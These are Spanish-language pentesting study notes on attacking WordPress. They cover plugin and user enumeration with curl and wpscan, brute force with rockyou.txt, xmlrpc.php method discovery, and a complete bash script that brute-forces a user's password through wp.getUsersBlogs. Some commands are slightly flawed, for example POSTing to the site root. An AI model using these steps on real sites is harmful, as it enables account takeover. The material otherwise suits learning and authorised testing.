#enumeracion #cms #wp

Un gestor de contenido es una herramienta que permite la creación, gestión y publicación de contenidos digitales en la web, como por ejemplo páginas web, blogs, tiendas en línea, entre otros.

WordPress es un CMS de código abierto que fue lanzado en el 2003, es utilizado por múltiples páginas web y se caracteriza por su facilidad de uso. Con WordPress los usuarios pueden crear sitios web sin necesidad de tener conocimientos de programación avanzados, **además cuenta con una gran variedad de plantillas y plugins para la creación del sitio**.
### Enumerar Plugins
Hay veces en las que no requerimos de herramientas para lograr enumerar plugins de un WordPress, una forma que tenemos es **ir a la ruta `/wp-content/plugins` o `/wp-content`** y si llegamos a tener capacidad de *directory listing* podríamos llegar a listar distintos plugins que emplee la página web.

---
Otra forma es usando el comando `curl` de consola **y realizar una solicitud a través de GET obteniendo el código fuente y filtrando por la palabra plugins**:
```bash
curl -s -X GET "https://dominio.com" | grep -i plugins
```
### Herramienta wpscan
Es una herramienta de código abierto que se utiliza para escanear sitios web en busca de vulnerabilidades de WordPress. Con `wpscan` podemos realizar una enumeración completa sobre la instalación de WordPress, **como la versión utilizada, los plugins y temas instalados, así como también enumerar usuarios validos para el sistema**. También nos permite realizar ataques de fuerza bruta para descubrir contraseñas o vulnerabilidades en plugins o temas instalados.

Para usar esta herramienta, haremos uso del parámetro `--url` a través del cual le indicaremos la URL del sitio web que utiliza WordPress como gestor de contenido:
```bash
wpscan --url https://dominio.com
```

Si queremos llegar a enumerar mas cosas, **podemos hacer uso del parámetro `-e` o `--enumerate`** a través del cual le podemos indicar si queremos enumerar plugins vulnerables, temas vulnerables, usuarios, etc:
```bash
wpscan --url https://dominio.com --enumerate vp,u
```
**Principales parámetros que podemos enumerar**:
- **vp** -> Plugins vulnerables
- **vt** -> Temas vulnerables
- **u** -> Para enumerar usuarios
- **cb** -> Backup de configuración
---
#### API Token
Algo que debemos de tener en cuenta es que para que la herramienta, nos logre enumerar correctamente los plugins **debemos estar registrados en esta página web https://wpscan.com/api/ y generar un token**, este token, posteriormente se lo pasamos como parámetro para ser utilizado por el escaneo:
```bash
wpscan --url https://dominio.com -e vp,u --api-token="<<token>>"
```
Y de esta forma ya nos representara vulnerabilidades:
![[Pasted image 20261220102814.png|800x600]]

---
#### Ataque de fuerza bruta
Otra cosa que podemos hacer con esta herramienta es realizar un ataque de fuerza bruta:
```bash
wpscan --url https://dominio.com -U user -P /usr/share/wordlist/rockyou.txt
```
- `-U` -> Es para especificar el usuario, también podemos indicar un diccionario para probar usuarios.
- `-P` -> Para indicar la contraseña, en este caso un diccionario con las contraseñas a probar.
### Archivo xmlrpc.php
Este archivo es una característica que tiene WordPress que permite la comunicación entre el sitio web y aplicaciones externas utilizando el protocolo *XML-RPC* (_XML Remote Procedure Call_) es un **protocolo ligero de llamada a procedimiento remoto que permite que un programa le pida a otro, a través de internet o red, que ejecute una función usando XML** para codificar los datos y **HTTP** como transporte.
Este archivo, es utilizado por muchos plugins y aplicaciones móviles de WordPress para interactuar con el sitio web y realizar diversas tareas, como publicar contenido, actualizar el sitio y obtener información.

Sin embargo, si este archivo se encuentra expuesto puede ser abusado para aplicar **fuerza bruta** y descubrir **credenciales válidas** de los usuarios del sitio. Esto se debe a que xmlrpc.php permite a los atacantes realizar un número ilimitado de solicitudes de inicio de sesión sin ser bloqueados, lo que hace que la ejecución de un ataque de fuerza bruta sea relativamente sencilla.
#### Descubrir métodos
En este caso, vamos a abusar de este archivo que solo acepta peticiones HTTP a través del método POST, **y lo que espera que le enviemos es una estructura en XML** así que lo que haremos para descubrir los métodos que acepta es tramitar por POST la siguiente estructura XML:
```xml
<?xml version="1.0" encoding="utf-8"?> 
<methodCall> 
<methodName>system.listMethods</methodName> 
<params></params> 
</methodCall>
```
Mediante el siguiente comando:
```bash
curl -s -X POST "https://dominio.com" -d@file.xml
```
Al enviar este solicitud, el servidor nos responde con todos los métodos disponibles, entre ellos el **getUsersBlogs** que es el que nos sirve para la enumeración de usuarios:
![[Pasted image 20261220111413.png]]
#### Script en Bash
Mediante la siguiente estructura de XML, podemos llegar a enumerar credenciales validas:
```xml
<?xml version="1.0" encoding="UTF-8"?>
<methodCall> 
<methodName>wp.getUsersBlogs</methodName> 
<params> 
<param><value>\{\{your username\}\}</value></param> 
<param><value>\{\{your password\}\}</value></param> 
</params> 
</methodCall>
```
Así que basándonos en esta estructura podemos crear el siguiente script:
```bash
#!/usr/bin/bash

function ctrl_c() {
  echo -e "\n[!] Saliendo..."
  exit 1
}

#Ctrl + c
trap ctrl_c SIGINT

function createXML() {
  password=$1

  xmlFile="""
<?xml version=\"1.0\" encoding=\"UTF-8\"?>
<methodCall> 
<methodName>wp.getUsersBlogs</methodName> 
<params> 
<param><value>4t0micx</value></param> 
<param><value>$password</value></param> 
</params> 
</methodCall>
  """
  echo $xmlFile >file.xml

  response=$(curl -s -X POST "https://dominio.com" -d@file.xml)

  if [ ! "$(echo $response | grep 'Incorrect username or password')" ]; then
    echo -n "\n[+] La contraseña para el usuario 4t0micx es $password"
    exit 0
  fi
}

cat /usr/share/wordlist/rockyou.txt | while read password; do
  createXML $password
done
```